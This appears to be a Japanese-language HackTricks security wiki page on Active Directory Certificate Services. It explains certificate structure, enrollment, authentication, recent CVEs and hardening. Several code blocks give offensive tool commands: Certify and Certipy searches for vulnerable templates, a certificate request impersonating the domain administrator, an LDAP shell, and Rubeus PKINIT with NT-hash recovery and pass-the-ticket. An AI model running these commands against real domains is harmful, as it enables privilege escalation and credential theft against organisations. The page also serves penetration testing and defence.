# <span class="translation-source-anchor" id="ad-certificates"></span>AD 証明書

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction"></span>概要

### <span class="translation-source-anchor" id="components-of-a-certificate"></span>証明書の構成要素

- 証明書の**Subject**は、その所有者を示します。
- **公開鍵**は秘密鍵と対になり、証明書を正当な所有者に結び付けます。
- **有効期間**は、**NotBefore**と**NotAfter**の日付によって定義され、証明書が有効な期間を示します。
- 認証局（CA）が割り当てる一意の**シリアル番号**によって、各証明書を識別します。
- **発行者**は、証明書を発行したCAを指します。
- **SubjectAlternativeName**を使用すると、サブジェクトに追加の名前を設定でき、識別の柔軟性が高まります。
- **基本制約**は、証明書がCA用かエンドエンティティ用かを示し、使用上の制限を定義します。
- **拡張キー使用法（EKU）** は、オブジェクト識別子（OID）を通じて、コード署名やメールの暗号化など、証明書の具体的な用途を定めます。
- **署名アルゴリズム**は、証明書への署名に使用する方式を指定します。
- 発行者の秘密鍵で作成された**署名**により、証明書の真正性が保証されます。<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="special-considerations"></span>特別な考慮事項

- **サブジェクト代替名（SAN）** を使うと、証明書を複数のIDに適用できます。これは、複数のドメインを持つサーバーに不可欠です。攻撃者がSANの指定を操作してなりすますリスクを避けるため、安全な発行プロセスが重要です。<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="certificate-authorities-cas-in-active-directory-ad"></span>Active Directory（AD）の認証局（CA）

AD CSは、ADフォレスト内のCA証明書を、固有の役割を持つ指定コンテナーを通じて管理します。<sup>[[4]](#references)</sup>

- **Certification Authorities**コンテナーには、信頼されたルートCA証明書が格納されます。
- **Enrolment Services**コンテナーには、エンタープライズCAとその証明書テンプレートの詳細が格納されます。
- **NTAuthCertificates**オブジェクトには、AD認証で使用を許可されたCA証明書が含まれます。
- **AIA（Authority Information Access）** コンテナーは、中間CA証明書およびクロスCA証明書を使った証明書チェーンの検証を支援します。

### <span class="translation-source-anchor" id="certificate-acquisition-client-certificate-request-flow"></span>証明書の取得：クライアント証明書の要求フロー

1. 要求プロセスは、クライアントがエンタープライズCAを見つけるところから始まります。
2. 公開鍵と秘密鍵のペアを生成した後、公開鍵やその他の詳細情報を含むCSRを作成します。
3. CAは利用可能な証明書テンプレートに照らしてCSRを評価し、テンプレートの権限に基づいて証明書を発行します。
4. 承認されると、CAは秘密鍵で証明書に署名し、クライアントに返します。<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="certificate-templates"></span>証明書テンプレート

AD内で定義されるこれらのテンプレートには、許可されるEKUや登録・変更権限など、証明書を発行するための設定と権限が定められており、証明書サービスへのアクセス管理に不可欠です。<sup>[[4]](#references)</sup>

**テンプレートのスキーマバージョンは重要です。** 従来の**v1**テンプレート（組み込みの**WebServer**テンプレートなど）には、最新の制御機能がいくつかありません。**ESC15/EKUwu**の研究では、**v1テンプレート**の場合、要求者がCSRに埋め込んだ**アプリケーションポリシー/EKU**が、テンプレートに設定されたEKUよりも**優先される**ことが示されました。これにより、登録権限しかなくても、クライアント認証、登録エージェント、またはコード署名用の証明書を取得できます。**v2/v3テンプレート**を優先し、v1の既定テンプレートを削除または置き換え、EKUを意図した用途に厳密に限定してください。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="certificate-enrollment"></span>証明書の登録

証明書の登録プロセスは、管理者が**証明書テンプレートを作成**することから始まり、その後、エンタープライズ証明機関（CA）によって**公開**されます。これにより、クライアントがテンプレートを使って登録できるようになります。この手順では、Active Directoryオブジェクトの`certificatetemplates`フィールドにテンプレート名を追加します。<sup>[[4]](#references)</sup>

クライアントが証明書を要求するには、**登録権限**が付与されている必要があります。これらの権限は、証明書テンプレート自体とエンタープライズCAのセキュリティ記述子によって定義されます。要求を成功させるには、両方の場所で権限を付与する必要があります。<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="template-enrollment-rights"></span>テンプレートの登録権限

これらの権限はアクセス制御エントリ（ACE）で指定され、次のような許可が記載されています。<sup>[[4]](#references)</sup>

- **Certificate-Enrollment**権限と**Certificate-AutoEnrollment**権限。それぞれに固有のGUIDが関連付けられています。
- **ExtendedRights**は、すべての拡張権限を許可します。
- **FullControl/GenericAll**は、テンプレートに対する完全な制御を提供します。

### <span class="translation-source-anchor" id="enterprise-ca-enrollment-rights"></span>エンタープライズCAの登録権限

CAの権限は、そのセキュリティ記述子に記載されており、証明機関の管理コンソールから確認できます。一部の設定では、低い権限のユーザーにリモートアクセスを許可することもでき、セキュリティ上の懸念となる可能性があります。<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="additional-issuance-controls"></span>追加の発行制御

次のような制御が適用される場合があります。<sup>[[4]](#references)</sup>

- **管理者の承認**：証明書管理者が承認するまで、要求を保留状態にします。
- **登録エージェントと許可された署名**：CSRに必要な署名の数と、必要なアプリケーションポリシーOIDを指定します。

### <span class="translation-source-anchor" id="methods-to-request-certificates"></span>証明書の要求方法

証明書は、次の方法で要求できます。<sup>[[4]](#references)</sup>

1. **Windows クライアント証明書登録プロトコル** (MS-WCCE)。DCOM インターフェイスを使用します。
2. **ICertPassage リモート プロトコル** (MS-ICPR)。名前付きパイプまたは TCP/IP を使用します。
3. **証明書登録 Web インターフェイス**。証明機関 Web 登録の役割がインストールされている必要があります。
4. **証明書登録サービス** (CES)。証明書登録ポリシー (CEP) サービスと組み合わせて使用します。
5. ネットワーク デバイス向けの**ネットワーク デバイス登録サービス** (NDES)。Simple Certificate Enrollment Protocol (SCEP) を使用します。

Windows ユーザーは、GUI (`certmgr.msc` または `certlm.msc`) や、コマンドライン ツール (`certreq.exe` または PowerShell の `Get-Certificate` コマンド) からも証明書を要求できます。

```bash
# Example of requesting a certificate using PowerShell
Get-Certificate -Template "User" -CertStoreLocation "cert:\\CurrentUser\\My"
```

## <span class="translation-source-anchor" id="certificate-authentication"></span>証明書認証

Active Directory (AD) は、主に **Kerberos** と **Secure Channel (Schannel)** プロトコルを使用した証明書認証をサポートしています。<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="kerberos-authentication-process"></span>Kerberos 認証プロセス

Kerberos 認証プロセスでは、ユーザーの Ticket Granting Ticket (TGT) 要求に、ユーザーの証明書の**秘密鍵**を使って署名します。この要求は、証明書の**有効性**、**パス**、**失効状態**など、ドメイン コントローラーによる複数の検証を受けます。検証では、証明書が信頼された発行元のものであること、および発行者が**NTAUTH 証明書ストア**に存在することも確認します。検証に成功すると、TGT が発行されます。AD 内の **`NTAuthCertificates`** オブジェクトは、次の場所にあり、

```bash
CN=NTAuthCertificates,CN=Public Key Services,CN=Services,CN=Configuration,DC=<domain>,DC=<com>
```

証明書認証の信頼を確立するうえで中心的な役割を果たします。<sup>[[4]](#references)</sup>

**KB5014754** の展開以降、最新の Kerberos 証明書認証では、EKU だけでなく**マッピングの強度**が重要になっています。<sup>[[2]](#references)</sup> セキュリティ強化されたフォレストでは、

- **UPN/DNS SAN** しか含まない証明書では、ログオンに不十分な場合があります。
- KDC は**強力なバインド**を優先します。通常は**SID セキュリティ拡張** (`1.3.6.1.4.1.311.25.2`)、または `altSecurityIdentities` における強力な明示的マッピングが該当します。
- 証明書に強力なマッピングがない場合、DC は互換モードでは**Kdcsvc イベント ID 39/41**を記録し、強制モードでは認証を拒否します。
- 複合的な攻撃経路では、**ESC9/ESC16**が重要です。これらは発行される証明書から SID 拡張を削除するため、攻撃経路が対応していれば、攻撃者は明示的マッピングや SAN URL の SID 形式に依存することになります。

### <span class="translation-source-anchor" id="secure-channel-schannel-authentication"></span>Secure Channel (Schannel) 認証

Schannel は安全な TLS/SSL 接続を実現します。ハンドシェイク中にクライアントが証明書を提示し、その検証に成功すると、アクセスが許可されます。<sup>[[5]](#references)</sup> 証明書を AD アカウントにマッピングする方法には、Kerberos の **S4U2Self** 機能や、証明書の **Subject Alternative Name (SAN)** などがあります。<sup>[[4]](#references)</sup>

Schannel は、**PKINIT** を利用できない場合の実用的な代替手段でもあります。たとえば、ドメインコントローラーに適切な **スマートカードログオン**証明書がない場合、`certipy auth`/PKINIT ツールでは TGT を取得できないことがありますが、同じ証明書を認証や LDAP 操作のために **LDAPS** または **LDAP StartTLS** で引き続き使用できる場合があります。

### <span class="translation-source-anchor" id="ad-certificate-services-enumeration"></span>AD 証明書サービスの列挙

AD の証明書サービスは LDAP クエリを通じて列挙でき、**エンタープライズ証明機関（CA）** とその構成に関する情報を明らかにできます。これは、特別な権限を持たないドメイン認証済みユーザーなら誰でも利用できます。<sup>[[4]](#references)</sup> 列挙には、**[Certify](https://github.com/GhostPack/Certify)** や **[Certipy](https://github.com/ly4k/Certipy)** などのツールが AD CS 環境の列挙と脆弱性評価に使用されます。<sup>[[6]](#references)</sup>

これらのツールを使うコマンドの例を以下に示します。

```bash
# Enumerate trusted root CA certificates, Enterprise CAs, and web endpoints
Certify.exe cas

# Identify vulnerable templates and dump relevant permissions
Certify.exe find /vulnerable
Certify.exe find /showAllPermissions
Certify.exe pkiobjects /showAdmins

# Certipy 5.x enumeration focused on enabled/vulnerable templates
certipy find -enabled -vulnerable -hide-admins -u john@corp.local -p Passw0rd -dc-ip 10.10.10.10

# Save JSON/CSV output for offline review or BloodHound correlation
certipy find -json -output corp_adcs -u john@corp.local -p Passw0rd -dc-ip 10.10.10.10

# Request a certificate over the Web Enrollment endpoint or DCOM/RPC
certipy req -web -ca corp-CA -target ca.corp.local -template WebServer -upn john@corp.local -dns www.corp.local
certipy req -ca corp-CA -target ca.corp.local -template User -upn administrator@corp.local -sid S-1-5-21-...-500

# Use the issued certificate either for PKINIT or directly for LDAP Schannel auth
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10 -ldap-shell

# Enumerate Enterprise CAs and certificate templates with certutil
certutil.exe -TCAInfo
certutil -v -dstemplate
```

### <span class="translation-source-anchor" id="certify-enumeration-flags-and-pkinit-with-rubeus"></span>Certify の列挙フラグと Rubeus による PKINIT

以下の Certify コマンドの各バリエーションでは、それぞれ異なるフィルターと出力オプションが保持されます。<sup>[[6]](#references)</sup>

```bash
# Enumerate trusted root CA certificates, Enterprise CAs and HTTP enrollment endpoints
# Useful flags: /domain, /path, /hideAdmins, /showAllPermissions, /skipWebServiceChecks
Certify.exe cas [/ca:SERVER\ca-name | /domain:domain.local | /path:CN=Configuration,DC=domain,DC=local] [/hideAdmins] [/showAllPermissions] [/skipWebServiceChecks]

# Identify vulnerable certificate templates and filter for common abuse cases
Certify.exe find
Certify.exe find /vulnerable [/currentuser]
Certify.exe find /enrolleeSuppliesSubject   # ESC1 candidates (CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT)
Certify.exe find /clientauth                # templates with client-auth EKU
Certify.exe find /showAllPermissions        # include template ACLs in output
Certify.exe find /json /outfile:C:\Temp\adcs.json

# Enumerate PKI object ACLs (Enterprise PKI container, templates, OIDs) – useful for ESC4/ESC7 discovery
Certify.exe pkiobjects [/domain:domain.local] [/showAdmins]

# Use Certipy for enumeration and identifying vulnerable templates
certipy find -vulnerable -u john@corp.local -p Passw0rd -dc-ip 172.16.126.128

# Enumerate Enterprise CAs and certificate templates with certutil
certutil.exe -TCAInfo
certutil -v -dstemplate
```

Rubeus では、パスワードで保護された PFX 証明書を使って PKINIT 認証を行い、TGT を要求することもできます。省略可能な `/getcredentials` スイッチは、U2U サービスチケットを要求し、アカウントの NT ハッシュの復元を試みます。<sup>[[7]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:<USER> /certificate:C:\temp\leaked.pfx /password:<PFX_PASSWORD> /getcredentials /ptt
```

ESC 固有のテンプレートや CA の悪用については、[AD CS によるドメイン権限昇格](ad-certificates/domain-escalation.md)を参照してください。

---

## <span class="translation-source-anchor" id="recent-vulnerabilities--security-updates-2022-2025"></span>最近の脆弱性とセキュリティ更新（2022～2025年）

| 年 | ID / 名称 | 影響 | 要点 |
|------|-----------|--------|----------------|
| 2022 | **CVE-2022-26923** – 「Certifried」 / ESC6 | PKINIT 中にコンピューターアカウントの証明書を偽装することによる*権限昇格*。 | 修正プログラムは**2022年5月10日**のセキュリティ更新プログラムに含まれています。監査機能と強力なマッピング制御は**KB5014754**で導入されました。現在、環境は*完全適用*モードにする必要があります。  |
| 2023 | **CVE-2023-35350 / 35351** | AD CS の Web Enrollment（certsrv）および CES ロールにおける*リモートコード実行*。 | 公開されている PoC は限られていますが、脆弱な IIS コンポーネントが内部ネットワークに公開されているケースはよくあります。**2023年7月**のパッチチューズデーで修正済みです。  |
| 2024 | **CVE-2024-49019** – 「EKUwu」 / ESC15 | **v1 テンプレート**では、登録権限を持つ要求者が CSR に**アプリケーションポリシー/EKU**を埋め込むことができ、テンプレートの EKU より優先されるため、クライアント認証、登録エージェント、またはコード署名用の証明書が発行される可能性があります。 | **2024年11月12日**時点で修正済みです。v1 テンプレート（既定の WebServer など）を置き換えるか、後継のテンプレートを作成し、EKU を用途に応じて制限するとともに、登録権限を制限してください。 |

### <span class="translation-source-anchor" id="microsoft-hardening-timeline-kb5014754"></span>Microsoftの強化タイムライン（KB5014754）

Microsoftは、Kerberos証明書認証を脆弱な暗黙的マッピングから移行するため、3段階の展開（互換性 → 監査 → 強制）を導入しました。**2025年2月11日**以降、`StrongCertificateBindingEnforcement`レジストリ値が設定されていない場合、ドメインコントローラーは自動的に**完全な強制**に切り替わります。Microsoftはその後、**2025年9月9日**のセキュリティ更新プログラムまで互換モードへのフォールバックを可能にするよう、タイムラインを更新しました。<sup>[[2]](#references)</sup>管理者は次の対応を行ってください。

1. すべてのDCとAD CSサーバーにパッチを適用する（2022年5月以降）。
2. *監査*フェーズ中に、脆弱なマッピングを示すイベントID 39/41を監視する。
3. 新しい**SID拡張**を含むクライアント認証証明書を再発行するか、強制適用によって脆弱なマッピングがブロックされる前に、強力な手動マッピングを構成する。

### <span class="translation-source-anchor" id="operator-notes-for-hardened-forests"></span>強化されたフォレストでの運用上の注意

- 2025年以降の環境では、**ESC1/ESC6だけがすべてではありません**。別のプリンシパルの証明書を要求する場合、通常はSID拡張や明示的なマッピングなど、強力なマッピングを示す情報も必要です。
- **ESC15（EKUwu）** は、未適用の環境で特に有効です。**v1**の**WebServer**など、本来は無害なテンプレートに**アプリケーションポリシー**を挿入し、認証または登録エージェントとして機能できる証明書に変えるためです。Kerberos PKINITでは引き続きEKUが評価されますが、**LDAP Schannel**はアプリケーションポリシーも認識するため、LDAPベースの悪用は依然として可能です。<sup>[[1]](#references)</sup>
- **ESC16**はCA全体に適用される設定です。CAがSIDセキュリティ拡張を全体的に無効にすると、攻撃チェーンが別のサポート対象形式でSIDを挿入しない限り、発行されるすべての証明書でマッピングがより脆弱な方式に戻ります。
- **ESC7の権限はそれぞれ異なります。** CAの`ManageCA`権限を付与すると、`EDITF_ATTRIBUTESUBJECTALTNAME2`（ESC6）などの設定を変更できる場合があります。一方、`ManageCertificates`は要求の承認を制御します。証明書マネージャー権限に対する明示的な拒否は、許可も設定されている場合でも、その承認経路をブロックできます。設定やテンプレートを組み合わせる前に、実効CA ACLを評価してください。[MicrosoftのCA ACL評価](https://learn.microsoft.com/en-us/defender-for-identity/security-assessment-edit-vulnerable-ca-setting)を参照してください。

---

## <span class="translation-source-anchor" id="detection--hardening-enhancements"></span>検出と強化の改善

* **Defender for Identity AD CSセンサー（2023～2024年）** では、ESC1～ESC8/ESC11のセキュリティ態勢評価が表示されるようになり、たとえば *「ドメインコントローラー以外へのドメインコントローラー証明書の発行」*（ESC8）や *「任意のアプリケーションポリシーを使った証明書登録を防止する」*（ESC15）などのリアルタイムアラートが生成されます。これらの検出機能を活用するため、すべてのAD CSサーバーにセンサーが展開されていることを確認してください。<sup>[[3]](#references)</sup>
* すべてのテンプレートで **「要求で指定」** オプションを無効にするか、対象を厳しく制限し、SAN/EKUを明示的に定義することを推奨します。
* 絶対に必要な場合を除き、テンプレートから**任意の用途**または**EKUなし**を削除します（ESC2のシナリオに対処）。
* 機密性の高いテンプレート（WebServer / CodeSigningなど）には、**マネージャーの承認**または専用の登録エージェントワークフローを必須にします。
* Web登録（`certsrv`）とCES/NDESエンドポイントを、信頼できるネットワーク内に限定するか、クライアント証明書認証の背後に配置します。
* ESC11（RPCリレー）を軽減するため、RPC登録の暗号化を強制します（`certutil -setreg CA\InterfaceFlags +IF_ENFORCEENCRYPTICERTREQUEST`）。このフラグは**既定で有効**ですが、レガシークライアント向けに無効化されていることが多く、その場合リレーのリスクが再び生じます。
* **IISベースの登録エンドポイント**を保護します（CES/Certsrv）：可能な場合はNTLMを無効にするか、HTTPSとExtended Protectionを必須にしてESC8リレーを防ぎます。

CAが実行されているホストでESC11を評価します。このホストはドメインコントローラーではなく、ドメインメンバーサーバーの場合があります。アクティブなCAの`InterfaceFlags`を`HKLM\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration`で確認します。値が読み取れない、または存在しない場合は結果不明であり、RPC暗号化が無効である証拠ではありません。`IF_ENFORCEENCRYPTICERTREQUEST`ビットがクリアされている場合は、設定上の手掛かりとなりますが、到達可能な登録RPCエンドポイント、強制可能な認証情報、および使用可能な証明書テンプレートがなお必要です。ESC8では、HTTP NTLMチャレンジだけでは不十分です。機能する登録エンドポイントが存在することを確認してください。

---

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [EKUwu：単なる別のAD CS ESCではない](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc)
- [2] [KB5014754：Windowsドメインコントローラーにおける証明書ベース認証の変更](https://support.microsoft.com/en-us/topic/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers-ad2c23b0-15d8-4340-a468-4d4f3b188f16)
- [3] [証明書のセキュリティ態勢評価 - Microsoft Defender for Identity](https://learn.microsoft.com/en-us/defender-for-identity/security-posture-assessments/certificates)
- [4] [Certified Pre-Owned：Active Directory Certificate Servicesの悪用](https://www.specterops.io/assets/resources/Certified_Pre-Owned.pdf)
- [5] [SSL/TLSクライアント認証とは？その仕組み](https://comodosslstore.com/blog/what-is-ssl-tls-client-authentication-how-does-it-work.html)
- [6] [GhostPack/Certify](https://github.com/GhostPack/Certify)
- [7] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)

{{#include ../../banners/hacktricks-training.md}}
